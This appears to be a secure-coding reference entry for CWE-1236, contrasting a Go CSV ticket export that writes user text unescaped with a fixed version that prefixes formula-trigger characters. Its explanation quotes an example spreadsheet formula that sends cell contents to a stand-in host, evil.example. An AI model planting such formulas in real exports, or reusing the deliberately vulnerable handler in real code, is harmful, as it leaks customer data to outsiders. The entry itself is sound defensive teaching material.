# CWE-1236
applicability: native
context: net/http + encoding/csv

## Vulnerable
```go
func exportTickets(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/csv")
	w.Header().Set("Content-Disposition", `attachment; filename="tickets.csv"`)
	cw := csv.NewWriter(w)
	cw.Write([]string{"id", "customer_email", "subject", "amount"})
	for _, t := range store.TicketsByID(r.Context()) {
		id := strconv.FormatInt(t.ID, 10)
>>> 		cw.Write([]string{id, t.CustomerEmail, t.Subject, t.RefundAmount.String()})
	}
	cw.Flush()
}
```

## Secure
```go
// text gives a leading ' to a value a spreadsheet would run as a formula, so it shows as text.
func text(s string) string {
	r, _ := utf8.DecodeRuneInString(s)
+++ 	if s != "" && strings.ContainsRune("=+-@\t\r＝＋－＠", r) {
		return "'" + s
	}
	return s
}

func exportTickets(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/csv")
	w.Header().Set("Content-Disposition", `attachment; filename="tickets.csv"`)
	cw := csv.NewWriter(w)
	cw.Write([]string{"id", "customer_email", "subject", "amount"})
	for _, t := range store.TicketsByID(r.Context()) {
		id := strconv.FormatInt(t.ID, 10)
+++ 		cw.Write([]string{id, text(t.CustomerEmail), text(t.Subject), t.RefundAmount.String()})
	}
	cw.Flush()
}
```

## Why
`encoding/csv` only handles CSV syntax (commas, quotes, newlines). It has no idea a spreadsheet will open the file, so a subject such as `=HYPERLINK("https://evil.example/?d="&B2&B3,"Open")` or `@SUM(...)` goes into the export unchanged and runs when an admin opens it.

## Fix
User-supplied text columns go through `text()`, which looks at the first rune and prefixes `'` for `=`, `+`, `-`, `@`, tab, CR and their full-width forms. The `id` and the amount are formatted by our own code from numbers, so they aren't escaped and a negative amount stays a number.
